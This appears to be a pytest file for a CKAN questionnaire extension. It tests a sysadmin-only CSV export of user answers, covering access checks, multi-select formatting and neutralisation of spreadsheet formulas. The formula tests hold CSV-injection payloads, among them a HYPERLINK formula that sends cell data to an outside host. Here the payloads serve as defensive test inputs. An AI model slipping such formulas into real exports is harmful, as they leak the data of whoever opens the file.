"""The CSV file with all answers, for sysadmins."""
import csv
import io
import os

import pytest

import ckan.model as model
from ckan.tests import factories

from ckanext.questionnaire.model import Answer, Question, answer_table

URL = "/download_answers"
HEADER = ["Username", "User Fullname", "User email", "Question", "Answer ",
          "Date answered"]


@pytest.fixture
def sysadmin(questionnaire_db):
    return factories.SysadminWithToken()


@pytest.fixture
def user(questionnaire_db):
    return factories.User(fullname="Ana Čolak", email="ana@example.com")


def auth(user):
    return {"Authorization": user["token"]}


def add_answer(question_id, user_id, text):
    model.Session.execute(answer_table.insert().values(
        id=f"answer-{user_id}-{question_id}", question_id=question_id,
        user_id=user_id, answer_text=text))
    model.Session.commit()


def download(app, sysadmin):
    """The rows of the file, without the header."""
    response = app.get(URL, headers=auth(sysadmin))
    assert response.status_code == 200
    rows = list(csv.reader(io.StringIO(response.data.decode("utf-8"))))
    assert rows[0] == HEADER
    return rows[1:]


def test_file(app, sysadmin, user, add_question):
    add_answer(add_question(), user["id"], 'Red, "dark"\nor Črna')

    response = app.get(URL, headers=auth(sysadmin))
    assert response.headers["Content-Type"] == "text/csv; charset=utf-8"
    assert response.headers["Content-Disposition"] in (
        "attachment; filename=answers.csv",
        'attachment; filename="answers.csv"')

    row, = download(app, sysadmin)
    assert row[:5] == [user["name"], "Ana Čolak", "ana@example.com",
                       "Favourite colour?", 'Red, "dark"\nor Črna']
    assert row[5] == str(model.Session.query(Answer).one().date_answered)


def test_without_answers(app, sysadmin):
    assert download(app, sysadmin) == []


def test_only_for_sysadmins(app, user, add_question):
    add_answer(add_question(), user["id"], "Red")

    for headers in ({}, auth(factories.UserWithToken())):
        response = app.get(URL, headers=headers)
        assert response.status_code == 400
        assert "ana@example.com" not in response.body


class TestWorkingFolder:

    def test_nothing_is_written(
            self, app, sysadmin, user, add_question, tmp_path, monkeypatch):
        """Not even for a moment: the folder doesn't exist any more."""
        add_answer(add_question(), user["id"], "Red")
        folder = tmp_path / "removed"
        folder.mkdir()
        monkeypatch.chdir(folder)
        folder.rmdir()

        assert len(download(app, sysadmin)) == 1

    @pytest.mark.parametrize("removed", ["deleted", "purged"])
    def test_removed_user(self, app, sysadmin, user, add_question, tmp_path,
                          monkeypatch, removed):
        add_answer(add_question(), user["id"], "Red")
        user_object = model.User.get(user["id"])
        if removed == "deleted":
            user_object.delete()
        else:
            user_object.purge()
        model.Session.commit()
        monkeypatch.chdir(tmp_path)

        response = app.get(URL, headers=auth(sysadmin))

        assert os.listdir(tmp_path) == []
        assert response.status_code == 200
        row, = download(app, sysadmin)
        assert row[0] == (
            user["name"] if removed == "deleted" else user["id"])
        assert row[4] == "Red"


class TestFormulas:

    @pytest.mark.parametrize("text", [
        "=1+1", "+1", "-1", "@SUM(A1)", "\t=1+1", "\r=1+1",
        '=HYPERLINK("http://example.com?"&A2,"Click")'])
    def test_every_column(self, app, sysadmin, add_question, text):
        user = factories.User(fullname=text)
        question_id = add_question()
        model.Session.query(Question).one().question_text = text
        model.Session.commit()
        add_answer(question_id, user["id"], text)

        row, = download(app, sysadmin)

        assert [row[1], row[3], row[4]] == ["'" + text] * 3

    @pytest.mark.parametrize("text", [
        "1+1=2", "a@example.com", "well-known", "'quoted'", ""])
    def test_other_text_is_unchanged(
            self, app, sysadmin, user, add_question, text):
        add_answer(add_question(), user["id"], text)

        row, = download(app, sysadmin)

        assert row[4] == text


class TestSelectMany:

    OPTIONS = ["Red", "Dark Red", "Red, dark", 'Say "hi"', "{braces}", "=1"]

    @pytest.mark.parametrize("stored,shown", [
        ("Red", "Red"),
        ("Red, dark", "Red, dark"),
        ("{braces}", "{braces}"),
        ('{Red,"Dark Red"}', "Red; Dark Red"),
        ('{"Red, dark","Say \\"hi\\"","{braces}"}',
         'Red, dark; Say "hi"; {braces}'),
        ("{=1,Red}", "'=1; Red"),
        (None, ""),
    ])
    def test_readable(
            self, app, sysadmin, user, add_question, stored, shown):
        add_answer(add_question("select_many", self.OPTIONS),
                   user["id"], stored)

        row, = download(app, sysadmin)

        assert row[4] == shown
        model.Session.expire_all()
        assert model.Session.query(Answer).one().answer_text == stored

    @pytest.mark.parametrize("question_type", ["text", "select_one"])
    def test_other_types_are_unchanged(
            self, app, sysadmin, user, add_question, question_type):
        add_answer(add_question(question_type), user["id"], "{Red,Blue}")

        row, = download(app, sysadmin)

        assert row[4] == "{Red,Blue}"
